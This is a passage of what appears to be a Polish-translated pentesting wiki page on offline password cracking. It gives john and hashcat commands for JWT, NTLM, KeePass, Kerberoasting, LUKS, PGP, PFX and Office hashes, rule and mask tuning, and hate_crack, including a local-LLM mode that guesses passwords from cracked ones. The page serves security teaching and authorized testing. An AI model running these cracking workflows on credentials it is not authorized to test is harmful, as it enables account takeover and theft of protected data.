python crackjwt.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc /usr/share/wordlists/rockyou.txt

#Bruteforce using john
python jwt2john.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc > jwt.john
john jwt.john #It does not work with Kali-John
```

### <span class="translation-source-anchor" id="ntlm-cracking"></span>Łamanie NTLM

```bash
Format:USUARIO:ID:HASH_LM:HASH_NT:::
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes
hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

### KeePass

```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>Obraz LUKS

#### <span class="translation-source-anchor" id="method-1"></span>Metoda 1

Zainstaluj: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>Metoda 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Inny samouczek dotyczący ataku brute force na LUKS: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>Klucz prywatny PGP/GPG

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>Klucz główny DPAPI

Użyj [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py), a następnie john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Kolumna chroniona hasłem w Open Office

Jeśli masz plik xlsx z kolumną chronioną hasłem, możesz ją odblokować:

- **Prześlij go na Dysk Google** , a hasło zostanie automatycznie usunięte
- Aby **usunąć** je **ręcznie**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>Certyfikaty PFX

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>Narzędzia

**Przykładowe skróty:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>Identyfikator skrótów

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>Listy słów

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Hasła**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Narzędzia do generowania list słów**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): Zaawansowany generator sekwencji klawiszy z konfigurowalnymi znakami bazowymi, układem klawiatury i trasami.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>Modyfikowanie haseł w Johnie

Przeczytaj _**/etc/john/john.conf**_ i skonfiguruj go

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Ataki Hashcatem

- **Atak słownikowy** (`-a 0`) z regułami

**Hashcat** zawiera już **folder z regułami** , ale [**tutaj znajdziesz inne ciekawe reguły**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Objaśnij pliki reguł i utwórz ich profil

Reguły Hashcat wykonują operacje kodu operacyjnego od lewej do prawej. Łatwo to błędnie odczytać, gdy operacje działają na pozycji zero: `^e ^h ^t` dodaje na początku `e`, następnie `h`, a potem `t`, zmieniając w ten sposób `password` w `thepassword`. Podstawienia porównują bajty z uwzględnieniem wielkości liter, więc reguła taka jak `sa@` nie powoduje zmian w przypadku wielkiej litery `A`. Przetestuj nieznane reguły na reprezentatywnych słowach bazowych zapisanych małymi i wielkimi literami oraz w mieszanej wielkości liter, zanim poświęcisz na nie czas GPU.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) może wyświetlać każdego kandydata pośredniego i podsumować rozkład kodów operacyjnych w całym pliku reguł. Statyczne zliczenia kodów operacyjnych pokazują, czy plik głównie dopisuje, dodaje na początku, zastępuje czy ucina znaki. Nie dowodzą, że dana reguła złamie hasło, ale pomagają dobrać zestaw reguł do zaobserwowanych wzorców haseł w populacji docelowej.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Ogranicz nadmiarowe reguły za pomocą dzienników debugowania

Tryb debugowania Hashcat rejestruje przekształcenia reguł oddzielnie od zwykłych danych o stanie i wynikach. Tryb `4` zapisuje `baseword:rule:candidate`; tryb `5` dopisuje źródłową listę słów. Zawsze jawnie ustawiaj `--debug-file`. W przeciwnym razie Hashcat otwiera plik `hashcat.debugfile` w swoim katalogu profilu, a przekierowanie stdout przechwytuje strumień konsoli, a nie te rekordy. Pliki debugowania są otwierane w trybie dopisywania, więc przed nowym pomiarem usuń lub obróć stary plik i zabezpiecz go, ponieważ zawiera słowa bazowe i kandydatów w postaci jawnej.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Użyj `frequency`, aby znaleźć najczęściej stosowane reguły, `basewords`, aby zmierzyć liczbę różnych danych wejściowych, oraz `candidates`, aby policzyć różne wyniki. Ranking kandydatów jest zwykle najlepszym punktem wyjścia do ograniczania zestawu, ponieważ często stosowana reguła może mimo to sprowadzać wiele danych wejściowych do zduplikowanych kandydatów. Skopiuj reguły o największej wartości do mniejszego pliku, uruchom go ponownie na pozostałych skrótach i porównaj raporty z kolejnych uruchomień. Tryb `5` pokazuje również, czy każda źródłowa lista słów wnosi użyteczne słowa bazowe; wymuś analizę za pomocą `--debug-mode 4` lub `--debug-mode 5`, gdy dwukropki w danych utrudniają automatyczne wykrywanie.<sup>[[6]](#references)[[9]](#references)</sup>

- Atak **łączący listy słów**

Za pomocą Hashcat można **połączyć 2 listy słów w 1** .\
Jeśli pierwsza lista zawierała słowo **„hello”** , a druga zawierała 2 wiersze ze słowami **„world”** i **„earth”**. Zostaną wygenerowane słowa `helloworld` i `helloearth`.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Ataki łączące listy według gramatyki (przykład zaszyfrowanego dokumentu Office)

Hasło może być długie i zawierać kilka klas znaków, a mimo to mieć niewielką **efektywną przestrzeń wyszukiwania** , jeśli odpowiada znanej gramatyce. W przypadku zaszyfrowanego dokumentu Office uzyskanego podczas autoryzowanej oceny narzędzie `office2john.py` wyodrębnia rekord weryfikacji hasła; umożliwia to lokalne zgadywanie bez blokad po nieudanych próbach, ograniczania liczby prób ani MFA. Nie omija to szyfrowania dokumentu.<sup>[[2]](#references)[[5]](#references)</sup>

Usuń pole nazwy pliku dodawane przez Johna, aby Hashcat otrzymał wyłącznie weryfikator:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Wybierz `-m` na podstawie wyodrębnionego prefiksu, a nie rozszerzenia pliku. Hashcat przypisuje `$office$*2007*`, `$office$*2010*` i `$office$*2013*` tryby `9400`, `9500` i `9600`; starsze rekordy `$oldoffice$0/$1` i `$oldoffice$3/$4` używają odpowiednio trybów `9700` i `9800`.<sup>[[3]](#references)</sup>

Jeśli informacje o ponownym użyciu haseł, zasadach, wskazówkach lub osobach znających użytkownika ujawnią schemat, taki jak `<word><number><optional !><word>`, umieść niezależnie wyliczalny prefiks w słowniku po lewej stronie. Ten przykład sprawdza liczby od `0` do `99`; zastąp zakres i przekształcenia danymi z oceny.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Tryb ataku Hashcat `1` dopisuje każdy wiersz prawego słownika do każdego wiersza lewego słownika, więc pliki zawierające odpowiednio `L` i `R` wierszy dają `L × R` kandydatów przed zastosowaniem jakichkolwiek reguł. Poniższe polecenie dotyczy konkretnie starszego rekordu `$oldoffice$3/$4`; w przypadku innych formatów pakietu Office zmień tryb.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Ten schemat wstępnego przetwarzania można zastosować do innych formatów weryfikowalnych offline: wyliczaj tylko prawdopodobne warianty wielkości liter, dat, separatorów, cyfr lub znaków interpunkcyjnych dla jednego składnika, a następnie połącz go z pozostałym składnikiem zamiast przeprowadzać atak brute force na nominalną pełną długość.<sup>[[4]](#references)[[5]](#references)</sup>

- **Atak maską** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Sprawdź poprawność plików `.hcmask` przed uruchomieniem

Nieprawidłowy wiersz może umknąć uwadze wśród poprawnych masek, dlatego przed uruchomieniem ataku sprawdź cały plik i oszacowaną przestrzeń kluczy. HashcatRosetta podaje numer błędnego wiersza i zwraca niezerowy kod zakończenia, jeśli choć jedna maska jest nieprawidłowa, dzięki czemu kontrolę można wykorzystać w skryptach lub CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Nie normalizuj plików masek za pomocą ogólnych parserów CSV ani tekstu. Hashcat obsługuje niestandardowe zestawy znaków `?1`–`?8`, traktuje `#` jako komentarz tylko wtedy, gdy jest pierwszym bajtem, i usuwa sekwencje ucieczki z ukośnikiem odwrotnym w jednym przebiegu, zanim zinterpretuje tokeny `?`. Dlatego początkowe białe znaki przed `#` są danymi maski, a znaki ucieczki mogą zmienić sekwencję z literału w token zestawu znaków lub odwrotnie.<sup>[[6]](#references)[[9]](#references)</sup>

- Atak Słownik + maska (`-a 6`) / Maska + słownik (`-a 7`)

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>Ukierunkowane przebiegi Hashcat z użyciem hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) koordynuje lokalne przebiegi Hashcat, gdy masz już plik z hashami i znasz tryb Hashcat. Hashcat trzeba zainstalować osobno. Sklonuj repozytorium wraz z podmodułami, uruchom `make`, a następnie rozpocznij sesję interaktywną; przykładowy tryb `1000` oznacza NTLM i nie jest uniwersalną wartością domyślną. Istniejące klony wymagają uruchomienia `git submodule update --init --recursive` przed użyciem opcji PCFG i PRINCE-LING.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Naucz się gramatyki na podstawie odzyskanych haseł jawnych.** Najpierw wykonaj przebieg ze słownikiem i regułami, a następnie wytrenuj `pcfg_cracker` na hasłach jawnych istotnych dla celu. Ustaw `pcfgRuleset` w pliku `config.json` na wytrenowany zestaw reguł i wybierz PCFG (pozycja menu `20`), aby przesyłać do Hashcat prawdopodobne struktury, lub PRINCE-LING (`21`), aby utworzyć bazową listę PRINCE kierowaną gramatyką. Ogranicz liczbę kandydatów generowanych przez oba narzędzia za pomocą `pcfgMaxCandidates` i `pcfgPrinceLingMaxCandidates`; hate_crack nie trenuje gramatyki za Ciebie. PCFG uczy się prawdopodobieństwa struktur, takich jak słowo bazowe z cyframi i symbolami, w odróżnieniu od stałej gramatyki użytej w [przykładzie kombinatora](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Wyprowadzaj reguły wstecz od znanych haseł.** Spoonman (menu `22`) pobiera korpus tekstu jawnego, w tym niepusty plik `.out` z bieżącej sesji, i wyprowadza słowa bazowe złożone z małych liter oraz reguły Hashcat, które odtwarzają zaobserwowane hasła. Uszeregowuje reguły według liczby haseł z korpusu, które odtwarzają. Zacznij od poziomu zapewniającego 50% pokrycia i zwiększaj go tylko wtedy, gdy uzasadnia to dodatkowa przestrzeń kluczy; łącz pochodne słowa bazowe z innymi odpowiednimi listami słów, gdy pokrycie ogranicza brakujący rdzeń, a nie jego modyfikacja. Hashcat akceptuje maksymalnie 31 funkcji na regułę, a jego alfabet pozycji umożliwia adresowanie tylko indeksów `0`–`35`; Spoonman używa dosłownego słowa bazowego i reguły niewykonującej żadnych operacji, gdy hasła nie da się zakodować. Bardzo duże korpusy mogą osiągnąć limit licznika o ograniczonym zużyciu pamięci, dlatego należy sprawdzić zgłaszany zakres pokrycia, zamiast zakładać pełną rekonstrukcję. Zobacz [działanie reguł Hashcat](#explain-and-profile-rule-files) przed ponownym samodzielnym użyciem wyniku.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Wybierz generator odpowiedni do dostępnych danych.** OMEN (`13`) uczy model przejść między znakami na podstawie listy haseł i wylicza kandydatów w kolejności prawdopodobieństwa, maksymalnie do `omenMaxCandidates`. Atak brute-force Markowa (`15`) może zamiast tego utworzyć tabelę `.hcstat2` na podstawie bieżących złamanych haseł z pliku `.out` lub wybranej listy i testować zakres długości zwiększany stopniowo. Gdy materiał dotyczący celu ma postać prozy, a nie haseł, N-gram (`16`) przekazuje korpus, w tym dane wejściowe gzip, do `ngramX.bin`; domyślny rozmiar grupy wynosi trzy. To alternatywy, a nie trzy kopie tej samej listy kandydatów.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Rozszerzaj tylko małe, wiarygodne pule.** Permutacja (`17`) przestawia wszystkie znaki w każdym słowie wejściowym, więc nawet jedno ośmioznakowe słowo daje `8!` możliwych ustawień. Combipow (`19`) generuje kombinacje niepustych podzbiorów z krótkiej puli słów do hasła; `-s` wstawia spacje, a narzędzie odrzuca dane wejściowe zawierające więcej niż 63 wiersze. Kombinator (`6`) może łączyć wiele list słów z separatorami za pomocą `--sepFill`; zwykłe łączenie dwóch list opisano powyżej w sekcji dotyczącej [natywnego kombinatora Hashcat](#hashcat-attacks).<sup>[[13]](#references)[[14]](#references)</sup>

**Ataki ze sprzężeniem zwrotnym w ramach budżetu.** Fingerprint (`5`) iteracyjnie rozszerza nowo złamane hasła, zwiększając długość fragmentów, zamiast ponownie rozwijać cały korpus w każdej rundzie; próg przestrzeni kluczy kombinacji pomija zbyt dużą próbę `-a 1`. Hybryda (`7`) wypróbowuje tańsze dekoracje `?s?d` przed szerszymi maskami dodawania prefiksu/sufiksu `?a`, a czas działania ogranicza `hcatHybridMaxRuntime`. Ma to znaczenie, ponieważ koszt przebiegu hybrydowego to iloczyn rozmiaru listy słów i przestrzeni maski, więc szeroka maska użyta z dużą listą może znacznie przewyższyć koszt początkowych przebiegów.<sup>[[13]](#references)[[14]](#references)</sup>

**Generuj kandydatów na podstawie odzyskanych haseł za pomocą lokalnego LLM.** Gdy początkowe podejście przyniesie niepusty `<hashfile>.out`, atak LLM w hate_crack (menu główne `12`, podmenu **Odzyskane hasła** `3`) może wywnioskować charakterystyczne dla celu słowa bazowe, lata, przyrostki i użycie wielkich liter, a następnie przekazać nowe kandydaty do Hashcat. W przypadku niewielkich korpusów odzyskane teksty jawne mogą zostać uwzględnione w monicie modelu; większe korpusy są zamiast tego streszczane w postaci statystyk. Ta metoda uogólnia zaobserwowane konwencje, zamiast jedynie odtwarzać powyższe, ustalone [reguły](#explain-and-profile-rule-files) lub [maski](#hashcat-attacks).<sup>[[13]](#references)[[14]](#references)</sup>

Skonfiguruj już udostępniony lokalny model Ollama w pliku `.env` hate_crack; model nie jest pobierany automatycznie. `OLLAMA_NO_CLOUD=true` odrzuca modele oznaczone jako chmurowe oraz adresy zdalnych punktów końcowych. Sam punkt końcowy localhost nie wystarczy: Ollama może zdalnie pośredniczyć w dostępie do modelu `-cloud`, a monity mogą zawierać odzyskane teksty jawne lub statystyki korpusu. To ustawienie nadal dopuszcza punkty końcowe w sieci prywatnej i nie wyklucza pośredniczącego serwera transportowego, dlatego przed wysłaniem danych klienta sprawdź ścieżkę wnioskowania.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Przed przydzieleniem większego budżetu porównaj liczbę uzyskanych kandydatów z tańszymi podejściami opartymi na regułach, maskach i modelach trenowanych na danych celu. Model generuje przypuszczenia; Hashcat nadal sprawdza je pod kątem zgodności z hashami.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Tryby Hashcat

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Łamanie skrótów haseł w Linuksie — plik /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Łamanie skrótów haseł w Windowsie

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Łamanie skrótów haseł popularnych aplikacji

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Wewnątrz GoBruteforcer: domyślne ustawienia serwerów generowane przez AI, słabe hasła i kampanie ukierunkowane na kryptowaluty](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [Kod źródłowy konwertera `office2john.py` programu John the Ripper](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Przykładowe skróty haseł Hashcat i tryby Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Atak kombinacyjny Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Planowanie zarządzania poświadczeniami](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Repozytorium HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Implementacja pliku debugowania w Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Pomoc wiersza poleceń Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: odczytywanie kamienia z Rosetty łamania haseł](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Repozytorium PCFG Cracker i sposób użycia](https://github.com/lakiw/pcfg_cracker)
- [11] [Repozytorium OMEN i podręcznik użytkownika](https://github.com/RUB-SysSec/OMEN)
- [12] [Pierwotny wątek Spoonman i projekt wyprowadzania reguł](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Repozytorium hate_crack i dokumentacja ataków](https://github.com/trustedsec/hate_crack)
- [14] [Co nowego w hate_crack od wersji 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Zasady dotyczące docelowych modeli LLM w hate_crack](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Użycie bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Samouczek bkcrack z tekstem jawnym](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [Repozytorium BruteSpray i sposób użycia](https://github.com/x90skysn3k/brutespray)
- [19] [Repozytorium bruter i sposób użycia](https://github.com/vflame6/bruter)
- [20] [Podręcznik użytkownika Cobalt Strike: uruchamianie serwera Team Server](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Ustawienia konfiguracji Neo4j: `dbms.security.auth_max_failed_attempts` i `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Blokada konta użytkownika w Vault](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
